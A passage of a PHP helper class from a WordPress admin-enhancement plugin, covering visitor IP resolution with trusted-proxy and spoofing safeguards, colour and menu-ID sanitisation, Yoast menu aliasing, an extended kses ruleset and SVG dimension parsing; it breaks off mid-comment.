<?php

namespace ASENHA\Classes;

use WP_Query;
/**
 * Class that provides common methods used throughout the plugin
 *
 * @since 2.5.0
 */
class Common_Methods {
    /**
     * Parse the stored custom_menu_titles value into a menu item ID => title map.
     *
     * The option is a comma-separated list of menu_item_id__Title pairs. Malformed
     * pairs (no separator, empty ID or empty title) are skipped, and the first pair
     * wins when an ID appears more than once. The ID is only used as a lookup key,
     * so it is stripped of tags but keeps its case and characters.
     *
     * @since 9.2.1
     * @param string|array $raw Raw custom_menu_titles value.
     * @return array Map of menu item ID to plain-text custom title.
     */
    public function parse_custom_menu_titles( $raw ) {
        if ( is_array( $raw ) ) {
            $raw = implode( ',', $raw );
        }
        $map = array();
        foreach ( explode( ',', (string) $raw ) as $pair ) {
            $pair = trim( $pair );
            if ( '' === $pair ) {
                continue;
            }
            $parts = explode( '__', $pair, 2 );
            // Title may legitimately contain '__'.
            if ( 2 !== count( $parts ) ) {
                continue;
            }
            $menu_item_id = trim( wp_strip_all_tags( $parts[0] ) );
            $title = sanitize_text_field( $parts[1] );
            if ( '' === $menu_item_id || '' === $title || isset( $map[$menu_item_id] ) ) {
                continue;
            }
            $map[$menu_item_id] = $title;
        }
        return $map;
    }

    /**
     * Allowed $_SERVER header keys for IP address override settings.
     *
     * @since 9.5.2
     */
    const ALLOWED_IP_OVERRIDE_HEADERS = array(
        'REMOTE_ADDR',
        'HTTP_X_FORWARDED_FOR',
        'HTTP_X_REAL_IP',
        'HTTP_CF_CONNECTING_IP',
        'HTTP_TRUE_CLIENT_IP',
        'HTTP_X_CLIENT_IP',
        'HTTP_CLIENT_IP',
        'HTTP_X_CLUSTER_CLIENT_IP',
        'HTTP_FASTLY_CLIENT_IP',
        'HTTP_X_SUCURI_CLIENTIP',
        'HTTP_X_ORIGINAL_FORWARDED_FOR'
    );

    /**
     * Get the allowlist of $_SERVER keys permitted as IP override headers.
     *
     * @since 9.5.2
     *
     * @return string[]
     */
    public static function get_allowed_ip_override_headers() {
        /**
         * Filters the $_SERVER keys allowed for IP header overrides.
         *
         * @since 9.5.2
         *
         * @param string[] $headers Allowed $_SERVER header keys.
         */
        $headers = apply_filters( 'asenha_allowed_ip_override_headers', self::ALLOWED_IP_OVERRIDE_HEADERS );
        $clean = array();
        foreach ( (array) $headers as $header ) {
            if ( is_string( $header ) ) {
                $normalized = strtoupper( trim( $header ) );
                if ( '' !== $normalized && 1 === preg_match( '/^(?:REMOTE_ADDR|HTTP_[A-Z0-9_]+)$/', $normalized ) ) {
                    $clean[] = $normalized;
                }
            }
        }
        return array_values( array_unique( $clean ) );
    }

    /**
     * Sanitize an IP override header setting.
     *
     * Accepts the allowlisted keys and any other request header key (`HTTP_*`), so
     * headers of proxies and CDNs not in the list keep working, e.g. HTTP_INCAP_CLIENT_IP
     * or HTTP_X_VERCEL_FORWARDED_FOR. Other $_SERVER keys (e.g. SERVER_ADDR) are rejected.
     * The header's value is only ever used when it is a valid IP address.
     *
     * @since 9.5.2
     *
     * @param mixed $header Raw setting value.
     * @return string Allowed $_SERVER key, or empty string if disallowed/empty.
     */
    public static function sanitize_ip_override_header( $header ) {
        if ( !is_scalar( $header ) ) {
            return '';
        }
        $normalized = strtoupper( trim( sanitize_text_field( (string) $header ) ) );
        if ( '' === $normalized ) {
            return '';
        }
        if ( in_array( $normalized, self::get_allowed_ip_override_headers(), true ) ) {
            return $normalized;
        }
        return ( 1 === preg_match( '/^HTTP_[A-Z0-9_]{1,60}$/', $normalized ) ? $normalized : '' );
    }

    /**
     * Whether an IP address is public, i.e. not in a private or reserved range.
     *
     * @since 9.5.2
     *
     * @param string $ip IP address.
     * @return bool
     */
    public function is_public_ip( $ip ) {
        return false !== filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE );
    }

    /**
     * Get configured trusted proxy IP addresses / CIDR ranges.
     *
     * Site owners can define the `ASENHA_TRUSTED_PROXIES` constant (array or
     * comma-separated string of IPv4/IPv6 addresses/CIDRs) or filter
     * `asenha_trusted_proxy_ips`. When non-empty, proxy headers are only honored
     * if REMOTE_ADDR matches a trusted proxy, and trusted proxy hops are skipped
     * while walking multi-IP headers right-to-left.
     *
     * @since 9.5.2
     *
     * @param string $for_which_module Module identifier.
     * @return string[]
     */
    public function get_trusted_proxy_ips( $for_which_module = 'limit-login-attempts' ) {
        $proxies = array();
        if ( defined( 'ASENHA_TRUSTED_PROXIES' ) ) {
            $raw = constant( 'ASENHA_TRUSTED_PROXIES' );
            if ( is_array( $raw ) ) {
                $proxies = $raw;
            } elseif ( is_string( $raw ) && '' !== trim( $raw ) ) {
                $proxies = explode( ',', $raw );
            }
        }
        /**
         * Filters the trusted reverse proxy IPs/CIDRs for IP header overrides.
         *
         * @since 9.5.2
         *
         * @param string[] $proxies          Trusted proxy IP addresses or CIDR ranges.
         * @param string   $for_which_module Module slug (e.g. 'limit-login-attempts').
         */
        $proxies = apply_filters( 'asenha_trusted_proxy_ips', $proxies, $for_which_module );
        $clean = array();
        foreach ( (array) $proxies as $entry ) {
            if ( is_string( $entry ) ) {
                $trimmed = trim( $entry );
                if ( '' !== $trimmed ) {
                    $clean[] = $trimmed;
                }
            }
        }
        return array_values( array_unique( $clean ) );
    }

    /**
     * Check whether an IPv4 or IPv6 address falls within an exact IP or CIDR range.
     *
     * @since 9.5.2
     *
     * @param string $ip   IP address to test.
     * @param string $cidr Exact IP or CIDR notation (e.g. `10.0.0.0/8`, `127.0.0.1`, `2001:db8::/32`).
     * @return bool
     */
    public function is_ip_in_cidr( $ip, $cidr ) {
        $ip = trim( (string) $ip );
        $cidr = trim( (string) $cidr );
        if ( '' === $ip || '' === $cidr ) {
            return false;
        }
        if ( false === strpos( $cidr, '/' ) ) {
            $ip_bin = @inet_pton( $ip );
            $cidr_bin = @inet_pton( $cidr );
            return false !== $ip_bin && false !== $cidr_bin && $ip_bin === $cidr_bin;
        }
        list( $subnet, $prefix_raw ) = explode( '/', $cidr, 2 );
        if ( !ctype_digit( $prefix_raw ) ) {
            return false;
        }
        $ip_bin = @inet_pton( $ip );
        $subnet_bin = @inet_pton( $subnet );
        if ( false === $ip_bin || false === $subnet_bin || strlen( $ip_bin ) !== strlen( $subnet_bin ) ) {
            return false;
        }
        $prefix = (int) $prefix_raw;
        $max = strlen( $ip_bin ) * 8;
        if ( $prefix < 0 || $prefix > $max ) {
            return false;
        }
        $full_bytes = intdiv( $prefix, 8 );
        $rem_bits = $prefix % 8;
        if ( $full_bytes > 0 && substr( $ip_bin, 0, $full_bytes ) !== substr( $subnet_bin, 0, $full_bytes ) ) {
            return false;
        }
        if ( $rem_bits > 0 ) {
            $mask = 0xff << 8 - $rem_bits & 0xff;
            if ( (ord( $ip_bin[$full_bytes] ) & $mask) !== (ord( $subnet_bin[$full_bytes] ) & $mask) ) {
                return false;
            }
        }
        return true;
    }

    /**
     * Check whether an IP matches any IP/CIDR entry in a list.
     *
     * @since 9.5.2
     *
     * @param string   $ip   IP address.
     * @param string[] $list Allowed IPs/CIDRs.
     * @return bool
     */
    private function is_ip_in_list( $ip, array $list ) {
        foreach ( $list as $cidr ) {
            if ( $this->is_ip_in_cidr( $ip, $cidr ) ) {
                return true;
            }
        }
        return false;
    }

    /**
     * Get IP of the current visitor/user. In use by Limit Login Attempts and Password Protection.
     *
     * Uses REMOTE_ADDR by default. When an allowlisted proxy header override is configured:
     * - If trusted proxy IPs/CIDRs are configured (ASENHA_TRUSTED_PROXIES / asenha_trusted_proxy_ips),
     *   the override header is honored only when REMOTE_ADDR belongs to a trusted proxy.
     * - Multi-IP headers (e.g. HTTP_X_FORWARDED_FOR) are parsed right-to-left, skipping any
     *   configured trusted proxy hops and private/reserved (internal) addresses, so a client
     *   cannot spoof a leftmost entry to bypass lockouts or lock out another IP.
     * - Invalid or missing override header values fall back to validated REMOTE_ADDR rather
     *   than collapsing visitors onto '0.0.0.0'.
     *
     * @since 2.5.0
     * @since 9.5.2 Allowlist override headers, parse multi-IP headers right-to-left, support trusted proxies, and fall back to REMOTE_ADDR.
     *
     * @param string $return_type      'ip' or 'header'.
     * @param string $for_which_module Module slug ('limit-login-attempts' or 'password-protection').
     * @return string
     */
    public function get_user_ip_address( $return_type = 'ip', $for_which_module = 'limit-login-attempts' ) {
        $options = get_option( ASENHA_SLUG_U, array() );
        $raw_header = '';
        switch ( $for_which_module ) {
            case 'limit-login-attempts':
                $raw_header = ( isset( $options['limit_login_attempts_header_override'] ) ? $options['limit_login_attempts_header_override'] : '' );
                break;
            case 'password-protection':
                $raw_header = ( isset( $options['password_protection_header_override'] ) ? $options['password_protection_header_override'] : '' );
                break;
        }
        $ip_address_header = self::sanitize_ip_override_header( $raw_header );
        // Read validated REMOTE_ADDR once so it can serve both trusted-proxy verification and fallback.
        $remote_addr_raw = ( isset( $_SERVER['REMOTE_ADDR'] ) && is_string( $_SERVER['REMOTE_ADDR'] ) ? trim( sanitize_text_field( wp_unslash( $_SERVER['REMOTE_ADDR'] ) ) ) : '' );
        $remote_addr = ( $this->is_ip_valid( $remote_addr_raw ) ? $remote_addr_raw : '' );
        // Attempt to resolve the visitor IP from the allowlisted proxy header.
        if ( '' !== $ip_address_header && 'REMOTE_ADDR' !== $ip_address_header && isset( $_SERVER[$ip_address_header] ) && is_string( $_SERVER[$ip_address_header] ) ) {
            $trusted_proxies = $this->get_trusted_proxy_ips( $for_which_module );
            $proxy_trusted = empty( $trusted_proxies ) || '' !== $remote_addr && $this->is_ip_in_list( $remote_addr, $trusted_proxies );
            if ( $proxy_trusted ) {
                $raw_header_value = sanitize_text_field( wp_unslash( $_SERVER[$ip_address_header] ) );
                $ip_list = array_values( array_filter( array_map( 'trim', explode( ',', $raw_header_value ) ), 'strlen' ) );
                if ( !empty( $ip_list ) ) {
                    $has_multiple = count( $ip_list ) > 1;
                    $resolved_ip = '';
                    $internal_ip = '';
                    // Standard reverse proxies append the peer IP on the right, so walk right-to-left
                    // and take the first valid IP that is not itself a configured trusted proxy.
                    // Private and reserved addresses are internal hops (e.g. a load balancer on 10.x)
                    // added by the site's own infrastructure, so they are skipped as long as a public
                    // address is found further left. Without this, every visitor behind such a hop
                    // would share one IP and one lockout. A visitor cannot use this to pick the
                    // address: they only control entries to the left of their own.
                    foreach ( array_reverse( $ip_list ) as $candidate_ip ) {
                        if ( !$this->is_ip_valid( $candidate_ip ) ) {
                            continue;
                        }
                        if ( !empty( $trusted_proxies ) && $this->is_ip_in_list( $candidate_ip, $trusted_proxies ) ) {
                            continue;
                        }
                        if ( !$this->is_public_ip( $candidate_ip ) ) {
                            if ( '' === $internal_ip ) {
                                $internal_ip = $candidate_ip;
                            }
                            continue;
                        }
                        $resolved_ip = $candidate_ip;
                        break;
                    }
                    // No public address in the header (e.g. an intranet site): use the rightmost internal one.
                    if ( '' === $resolved_ip ) {
                        $resolved_ip = $internal_ip;
                    }
                    if ( '' !== $resolved_ip ) {
                        if ( 'header' === $return_type ) {
                            return ( $has_multiple ? $ip_address_header . ' (multiple IP addresses)' : $ip_address_header );
                        }
                        return $resolved_ip;
                    }
                }
            }
        }
        // Default / fallback: unspoofable REMOTE_ADDR from the web server.
        if ( 'header' === $return_type ) {
            return 'REMOTE_ADDR';
        }
        return ( '' !== $remote_addr ? $remote_addr : '0.0.0.0' );
    }

    /**
     * Check if the supplied IP address is valid or not
     * 
     * @param  string  $ip an IP address
     * @link https://stackoverflow.com/q/1634782
     * @return boolean		true if supplied address is valid IP, and false otherwise
     */
    public function is_ip_valid( $ip ) {
        if ( empty( $ip ) ) {
            return false;
        }
        // Ref: https://www.php.net/manual/en/filter.filters.validate.php
        // Ref: https://www.php.net/manual/en/filter.constants.php#constant.filter-validate-ip
        // No need to specify which IP type to filter/check, e.g. filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4 )
        // This should check for both IPv4 and IPv6 addresses
        if ( false === filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4 ) && false === filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6 ) ) {
            return false;
        }
        if ( false !== filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV4 ) || false !== filter_var( $ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6 ) ) {
            return true;
        }
    }

    /**
     * Convert number of seconds into hours, minutes, seconds. In use by at least the Limit Login Attempts feature.
     *
     * @since 2.5.0
     */
    public function seconds_to_period( $seconds, $conversion_type ) {
        $period_start = new \DateTime('@0');
        $period_end = new \DateTime("@{$seconds}");
        if ( $conversion_type == 'to-days-hours-minutes-seconds' ) {
            return $period_start->diff( $period_end )->format( '%a days, %h hours, %i minutes and %s seconds' );
        } elseif ( $conversion_type == 'to-hours-minutes-seconds' ) {
            return $period_start->diff( $period_end )->format( '%h hours, %i minutes and %s seconds' );
        } elseif ( $conversion_type == 'to-minutes-seconds' ) {
            return $period_start->diff( $period_end )->format( '%i minutes and %s seconds' );
        } else {
            return $period_start->diff( $period_end )->format( '%a days, %h hours, %i minutes and %s seconds' );
        }
    }

    /**
     * Remove html tags and content inside the tags from a string
     *
     * When the entire title is a wrapper element (e.g. SureCart
     * `<span class="sc-menu-divider">Dashboard</span>`), the inner text is
     * recovered so AMO sortables are not blank. Badge/count spans after real
     * title text (e.g. Learn 22) stay stripped.
     *
     * @since 3.0.3
     */
    public function strip_html_tags_and_content( $string ) {
        // Strip HTML tags and content inside them. Ref: https://stackoverflow.com/a/39320168
        if ( !is_null( $string ) ) {
            $original = $string;
            if ( false === strpos( $string, 'fs-submenu-item' ) ) {
                $string = preg_replace( '@<(\\w+)\\b.*?>.*?</\\1>@si', '', $string );
            }
            // Strip any remaining HTML or PHP tags
            $string = strip_tags( $string );
            if ( '' === trim( (string) $string ) ) {
                $string = $this->extract_readable_text_from_html( $original );
            }
        }
        return $string;
    }

    /**
     * Extract readable text from a string that may contain HTML.
     *
     * Unlike strip_html_tags_and_content(), this method keeps the text inside tags,
     * e.g. it will turn `<span><img ...>Paymattic</span>` into `Paymattic`.
     *
     * @since 8.0.2
     *
     * @param string|null $html A string that may contain HTML.
     * @return string Readable plain text (may be empty).
     */
    public function extract_readable_text_from_html( $html ) {
        if ( null === $html ) {
            return '';
        }
        $text = wp_strip_all_tags( (string) $html, true );
        $charset = get_bloginfo( 'charset' );
        if ( empty( $charset ) ) {
            $charset = 'UTF-8';
        }
        $text = html_entity_decode( $text, ENT_QUOTES, $charset );
        $text = preg_replace( '/\\s+/u', ' ', $text );
        return trim( $text );
    }

    /**
     * Yoast SEO top-level menu CSS IDs that map to the same menu across roles.
     *
     * Administrators get toplevel_page_wpseo_dashboard. Non-administrators
     * (Editors, SEO Managers, SEO Editors) get toplevel_page_wpseo_page_academy
     * (newer Yoast) or toplevel_page_wpseo_workouts (older Yoast).
     *
     * @since 8.9.1
     *
     * @return array {
     *     @type string   $canonical Canonical menu ID (administrator).
     *     @type string[] $aliases   Non-administrator menu IDs.
     * }
     */
    public function get_yoast_seo_menu_id_aliases() {
        return array(
            'canonical' => 'toplevel_page_wpseo_dashboard',
            'aliases'   => array('toplevel_page_wpseo_page_academy', 'toplevel_page_wpseo_workouts'),
        );
    }

    /**
     * Yoast SEO admin page URL fragments that map across roles.
     *
     * @since 8.9.1
     *
     * @return array {
     *     @type string   $canonical Canonical page slug (administrator).
     *     @type string[] $aliases   Non-administrator page slugs.
     * }
     */
    public function get_yoast_seo_url_fragment_aliases() {
        return array(
            'canonical' => 'wpseo_dashboard',
            'aliases'   => array('wpseo_page_academy', 'wpseo_workouts'),
        );
    }

    /**
     * Append Yoast non-admin menu ID aliases when the canonical ID is present.
     *
     * @since 8.9.1
     *
     * @param array $menu_ids Indexed list of menu IDs.
     * @return array
     */
    public function expand_yoast_seo_menu_id_aliases( $menu_ids ) {
        if ( !is_array( $menu_ids ) || empty( $menu_ids ) ) {
            return $menu_ids;
        }
        $yoast = $this->get_yoast_seo_menu_id_aliases();
        if ( in_array( $yoast['canonical'], $menu_ids, true ) ) {
            foreach ( $yoast['aliases'] as $alias ) {
                if ( !in_array( $alias, $menu_ids, true ) ) {
                    $menu_ids[] = $alias;
                }
            }
        }
        return $menu_ids;
    }

    /**
     * Get menu hidden by toggle
     * 
     * @since 5.1.0
     */
    public function get_menu_hidden_by_toggle() {
        $menu_hidden_by_toggle = array();
        $options_extra = get_option( ASENHA_SLUG_U . '_extra', array() );
        $options = ( isset( $options_extra['admin_menu'] ) ? $options_extra['admin_menu'] : array() );
        if ( array_key_exists( 'custom_menu_hidden', $options ) ) {
            $menu_hidden = $options['custom_menu_hidden'];
            $menu_hidden = explode( ',', $menu_hidden );
            $menu_hidden_by_toggle = array();
            foreach ( $menu_hidden as $menu_id ) {
                $menu_hidden_by_toggle[] = $this->restore_menu_item_id( $menu_id );
            }
        }
        // Yoast SEO uses different menu IDs for admins vs non-admins; apply the same toggle-hide rules to both.
        $menu_hidden_by_toggle = $this->expand_yoast_seo_menu_id_aliases( $menu_hidden_by_toggle );
        // Also include Yoast page slugs so slug-based matching works for alias menus.
        $yoast_menu = $this->get_yoast_seo_menu_id_aliases();
        $yoast_menu_ids = array_merge( array($yoast_menu['canonical']), $yoast_menu['aliases'] );
        if ( !empty( array_intersect( $yoast_menu_ids, $menu_hidden_by_toggle ) ) ) {
            $yoast_frags = $this->get_yoast_seo_url_fragment_aliases();
            $frag_list = array_merge( array($yoast_frags['canonical']), $yoast_frags['aliases'] );
            foreach ( $frag_list as $frag ) {
                if ( !in_array( $frag, $menu_hidden_by_toggle, true ) ) {
                    $menu_hidden_by_toggle[] = $frag;
                }
            }
        }
        return $menu_hidden_by_toggle;
    }

    /**
     * Get user capabilities for which the "Show All/Less" menu toggle should be shown for
     * 
     * @since 5.1.0
     */
    public function get_user_capabilities_to_show_menu_toggle_for() {
        global $menu, $submenu;
        $menu_always_hidden = array();
        $user_capabilities_menus_are_hidden_for = array();
        $menu_hidden_by_toggle = $this->get_menu_hidden_by_toggle();
        // indexed array
        foreach ( $menu as $menu_key => $menu_info ) {
            foreach ( $menu_hidden_by_toggle as $hidden_menu_id ) {
                if ( false !== strpos( $menu_info[4], 'wp-menu-separator' ) ) {
                    $menu_item_id = $menu_info[2];
                } else {
                    $menu_item_id = $menu_info[5];
                }
                if ( $menu_item_id == $hidden_menu_id ) {
                    $user_capabilities_menus_are_hidden_for[] = $menu_info[1];
                }
            }
        }
        $user_capabilities_menus_are_hidden_for = array_unique( $user_capabilities_menus_are_hidden_for );
        return $user_capabilities_menus_are_hidden_for;
        // indexed array
    }

    /**
     * Transform menu item's ID
     * 
     * @since 5.1.0
     */
    public function transform_menu_item_id( $menu_item_id ) {
        // Transform e.g. edit.php?post_type=page ==> edit__php___post_type____page
        $menu_item_id_transformed = str_replace( array(
            ".",
            "?",
            "=/",
            "=",
            "&",
            "/",
            ";"
        ), array(
            "__",
            "___",
            "_______",
            "____",
            "_____",
            "______",
            "________"
        ), $menu_item_id );
        return $menu_item_id_transformed;
    }

    /**
     * Transform menu item's ID
     * 
     * @since 5.1.0
     */
    public function restore_menu_item_id( $menu_item_id_transformed ) {
        // Transform e.g. edit__php___post_type____page ==> edit.php?post_type=page
        $menu_item_id = str_replace( array(
            "________",
            "_______",
            "______",
            "_____",
            "____",
            "___",
            "__"
        ), array(
            ";",
            "=/",
            "/",
            "&",
            "=",
            "?",
            "."
        ), $menu_item_id_transformed );
        return $menu_item_id;
    }

    /**
     * Sanitize hexedecimal numbers used for colors
     *
     * @link https://plugins.trac.wordpress.org/browser/bm-custom-login/trunk/bm-custom-login.php
     * @param string $color Hex number to sanitize.
     * @return string
     */
    public function sanitize_hex_color( $color ) {
        if ( '' === $color ) {
            return '';
        }
        // Make sure the color starts with a hash.
        $color = '#' . ltrim( $color, '#' );
        // 3 or 6 hex digits, or the empty string.
        if ( preg_match( '|^#([A-Fa-f0-9]{3}){1,2}$|', $color ) ) {
            return $color;
        }
        return null;
    }

    /**
     * Whether a color string is a parseable hex value (#rgb or #rrggbb).
     *
     * @since 8.8.0
     *
     * @param string $color Color value.
     * @return bool
     */
    public function is_parseable_hex_color( $color ) {
        if ( !is_string( $color ) || '' === $color ) {
            return false;
        }
        $color = trim( $color );
        return (bool) preg_match( '/^#([A-Fa-f0-9]{3}|[A-Fa-f0-9]{6})$/', $color );
    }

    /**
     * Sanitize a CSS color value for Admin Menu Organizer custom menu styling.
     *
     * Allows hex, rgb/rgba, hsl/hsla, named colors, and CSS variables.
     *
     * @since 8.8.0
     *
     * @param string $color Color value.
     * @return string Sanitized color or empty string when invalid.
     */
    public function sanitize_menu_color_value( $color ) {
        if ( !is_string( $color ) ) {
            return '';
        }
        $color = trim( $color );
        if ( '' === $color ) {
            return '';
        }
        if ( strlen( $color ) > 100 ) {
            return '';
        }
        // Reject patterns that could break out of a CSS value context.
        if ( preg_match( '/[<>"\';{}\\\\]|url\\s*\\(/i', $color ) ) {
            return '';
        }
        if ( $this->is_parseable_hex_color( $color ) ) {
            return $color;
        }
        if ( preg_match( '/^var\\(--[a-zA-Z0-9_-]+\\)$/', $color ) ) {
            return $color;
        }
        if ( preg_match( '/^rgba?\\(\\s*[\\d.%\\s,]+\\s*\\)$/i', $color ) ) {
            return preg_replace( '/\\s+/', ' ', $color );
        }
        if ( preg_match( '/^hsla?\\(\\s*[\\d.%deg\\s,]+\\s*\\)$/i', $color ) ) {
            return preg_replace( '/\\s+/', ' ', $color );
        }
        if ( preg_match( '/^[a-zA-Z]+$/', $color ) ) {
            return strtolower( $color );
        }
        return '';
    }

    /**
     * Resolve manual text color mode to a hex value for menu background contrast.
     *
     * @since 8.8.0
     *
     * @param string $text_color_mode Text color mode: light or dark.
     * @return string Hex color.
     */
    public function get_menu_text_color_from_mode( $text_color_mode ) {
        if ( 'dark' === $text_color_mode ) {
            return '#3c434a';
        }
        return '#ffffff';
    }

    /**
     * Get the post ID of the most recent post in a custom post type
     * 
     * @since 6.4.1
     */
    public function get_most_recent_post_id( $post_type ) {
        $args = array(
            'post_type'      => $post_type,
            'posts_per_page' => 1,
            'orderby'        => 'date',
            'order'          => 'DESC',
        );
        $query = new WP_Query($args);
        if ( $query->have_posts() ) {
            $query->the_post();
            $post_id = get_the_ID();
            wp_reset_postdata();
            return $post_id;
        }
        return 0;
        // Return 0 if no posts found
    }

    /**
     * Extended ruleset for wp_kses() that includes SVG tag and it's children
     * 
     * @since 6.8.3
     */
    public function get_kses_extended_ruleset() {
        $kses_defaults = wp_kses_allowed_html( 'post' );
        // For SVG icons
        $svg_args = array(
            'svg'    => array(
                'class'           => true,
                'aria-hidden'     => true,
                'aria-labelledby' => true,
                'role'            => true,
                'xmlns'           => true,
                'width'           => true,
                'height'          => true,
                'viewbox'         => true,
                'viewBox'         => true,
            ),
            'g'      => array(
                'fill'            => true,
                'fill-rule'       => true,
                'stroke'          => true,
                'stroke-width'    => true,
                'stroke-linejoin' => true,
                'stroke-linecap'  => true,
            ),
            'title'  => array(
                'title' => true,
            ),
            'path'   => array(
                'd'               => true,
                'fill'            => true,
                'stroke'          => true,
                'stroke-width'    => true,
                'stroke-linejoin' => true,
                'stroke-linecap'  => true,
            ),
            'rect'   => array(
                'width'           => true,
                'height'          => true,
                'x'               => true,
                'y'               => true,
                'rx'              => true,
                'ry'              => true,
                'fill'            => true,
                'stroke'          => true,
                'stroke-width'    => true,
                'stroke-linejoin' => true,
                'stroke-linecap'  => true,
            ),
            'circle' => array(
                'cx'              => true,
                'cy'              => true,
                'r'               => true,
                'stroke'          => true,
                'stroke-width'    => true,
                'stroke-linejoin' => true,
                'stroke-linecap'  => true,
            ),
        );
        $kses_with_extras = array_merge( $kses_defaults, $svg_args );
        // For embedded PDF viewer
        $style_script_args = array(
            'style'  => true,
            'script' => array(
                'src' => true,
            ),
        );
        return array_merge( $kses_with_extras, $style_script_args );
    }

    /**
     * Get the singular label from a $post object
     * 
     * @since 6.9.3
     */
    function get_post_type_singular_label( $post ) {
        $post_type_singular_label = '';
        if ( property_exists( $post, 'post_type' ) ) {
            $post_type_object = get_post_type_object( $post->post_type );
            if ( is_object( $post_type_object ) && property_exists( $post_type_object, 'label' ) ) {
                $post_type_singular_label = $post_type_object->labels->singular_name;
            }
        }
        return $post_type_singular_label;
    }

    function is_in_block_editor() {
        $current_screen = get_current_screen();
        if ( method_exists( $current_screen, 'is_block_editor' ) && $current_screen->is_block_editor() ) {
            return true;
        } else {
            return false;
        }
    }

    /**
     * Check if WooCommerce is active
     * 
     * @since 6.9.9
     */
    public function is_woocommerce_active() {
        if ( function_exists( 'is_plugin_active' ) && is_plugin_active( 'woocommerce/woocommerce.php' ) ) {
            return true;
        } else {
            return false;
        }
    }

    /**
     * Convert HEX color to RGBA
     * 
     * @link https://stackoverflow.com/a/31934345
     * @since 7.0.0
     */
    public function hex_to_rgba( $hex, $alpha = false ) {
        $hex = str_replace( '#', '', trim( $hex ) );
        $length = strlen( $hex );
        $rgb['r'] = hexdec( ( $length == 6 ? substr( $hex, 0, 2 ) : (( $length == 3 ? str_repeat( substr( $hex, 0, 1 ), 2 ) : 0 )) ) );
        $rgb['g'] = hexdec( ( $length == 6 ? substr( $hex, 2, 2 ) : (( $length == 3 ? str_repeat( substr( $hex, 1, 1 ), 2 ) : 0 )) ) );
        $rgb['b'] = hexdec( ( $length == 6 ? substr( $hex, 4, 2 ) : (( $length == 3 ? str_repeat( substr( $hex, 2, 1 ), 2 ) : 0 )) ) );
        if ( false !== $alpha ) {
            $rgb['a'] = $alpha;
        }
        // Return array of r, g, b and a
        // return $rgb;
        // Return rgb(255,255,255) or rgba(255,255,255,.5)
        return implode( array_keys( $rgb ) ) . '(' . implode( ', ', $rgb ) . ')';
    }

    /**
     * Increases or decreases the brightness of a color by a percentage of the current brightness.
     *
     * @param   string  $hex        Supported formats: `#FFF`, `#FFFFFF`, `FFF`, `FFFFFF`
     * @param   float   $adjustment_percentage  A number between -1 and 1. E.g. 0.3 = 30% lighter; -0.4 = 40% darker.
     *
     * @return  string
     *
     * @link 	https://stackoverflow.com/a/54393956
     * @author  maliayas
     */
    function adjust_bnrightness( $hex, $adjustment_percentage ) {
        $hex = ltrim( $hex, '#' );
        if ( strlen( $hex ) == 3 ) {
            $hex = $hex[0] . $hex[0] . $hex[1] . $hex[1] . $hex[2] . $hex[2];
        }
        $hex = array_map( 'hexdec', str_split( $hex, 2 ) );
        foreach ( $hex as &$color ) {
            $adjustableLimit = ( $adjustment_percentage < 0 ? $color : 255 - $color );
            $adjustAmount = ceil( $adjustableLimit * $adjustment_percentage );
            $color = str_pad(
                dechex( $color + $adjustAmount ),
                2,
                '0',
                STR_PAD_LEFT
            );
        }
        return '#' . implode( $hex );
    }

    /**
     * Detect if a color is light or dark
     * 
     * @link https://stackoverflow.com/a/12228730
     * @since 7.0.0
     */
    public function is_color_dark( $hex ) {
        $hex = str_replace( '#', '', trim( (string) $hex ) );
        if ( 3 === strlen( $hex ) ) {
            $hex = $hex[0] . $hex[0] . $hex[1] . $hex[1] . $hex[2] . $hex[2];
        }
        if ( 6 !== strlen( $hex ) || !ctype_xdigit( $hex ) ) {
            return true;
        }
        $r = hexdec( substr( $hex, 0, 2 ) );
        $g = hexdec( substr( $hex, 2, 2 ) );
        $b = hexdec( substr( $hex, 4, 2 ) );
        $lightness = (max( $r, $g, $b ) + min( $r, $g, $b )) / 510.0;
        // HSL algorithm
        return $lightness <= 0.8;
    }

    /**
     * Return SVG for small triangle in place of using &#9654; HTMl character
     * which may be converted to emoticon by the browser or app
     * 
     * @since 7.2.0
     */
    public function get_svg_triangle() {
        return '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10" viewBox="0 0 16 16"><path fill="currentColor" d="M14.222 6.687a1.5 1.5 0 0 1 0 2.629l-10 5.499A1.5 1.5 0 0 1 2 13.5V2.502a1.5 1.5 0 0 1 2.223-1.314z"/></svg>';
    }

    /**
     * Get intrinsic width/height dimensions from a local SVG file.
     *
     * Some SVGs use percentage width/height attributes (e.g. width="100%" height="100%").
     * In those cases, a correct aspect ratio should be derived from the viewBox instead.
     *
     * @since 9.2.0
     *
     * @param string $svg_path Absolute path to a local SVG file.
     * @return array{width:int,height:int} Intrinsic dimensions if known, otherwise 0/0.
     */
    public function get_svg_intrinsic_dimensions_from_file( $svg_path ) {
        $dims = array(
            'width'  => 0,
            'height' => 0,
        );
        $svg_path = (string) $svg_path;
        if ( '' === $svg_path ) {
            return $dims;
        }
        $ext = strtolower( (string) pathinfo( $svg_path, PATHINFO_EXTENSION ) );
        if ( 'svg' !== $ext ) {
            return $dims;
        }
        if ( !file_exists( $svg_path ) ) {
            return $dims;
        }
        // Safely parse SVG XML without allowing network access.
        $prev_internal_errors = libxml_use_internal_errors( true );
        $svg = simplexml_load_file( $svg_path, 'SimpleXMLElement', LIBXML_NONET | LIBXML_NOCDATA );
        libxml_clear_errors();
        libxml_use_internal_errors( $prev_internal_errors );
        if ( false === $svg ) {
            return $dims;
        }
        $attributes = $svg->attributes();
        $width_raw = ( isset( $attributes->width ) ? trim( (string) $attributes->width ) : '' );
        $height_raw = ( isset( $attributes->height ) ? trim( (string) $attributes->height ) : '' );
        $view_box = ( isset( $attributes->viewBox ) ? trim( (string) $attributes->viewBox ) : '' );
        $length_dims = $this->parse_svg_width_height_pair( $width_raw, $height_raw );
        if ( $length_dims['width'] > 0 && $length_dims['height'] > 0 ) {
            return $length_dims;
        }
        $vb_dims = $this->parse_svg_viewbox_dimensions( $view_box );
        if ( $vb_dims['width'] > 0 && $vb_dims['height'] > 0 ) {
            return $vb_dims;
        }
        return $dims;
    }

    /**
     * Parse SVG width/height attributes when both values are absolute lengths.
     *
     * If either value is percentage-based (contains "%") or otherwise not parseable as an
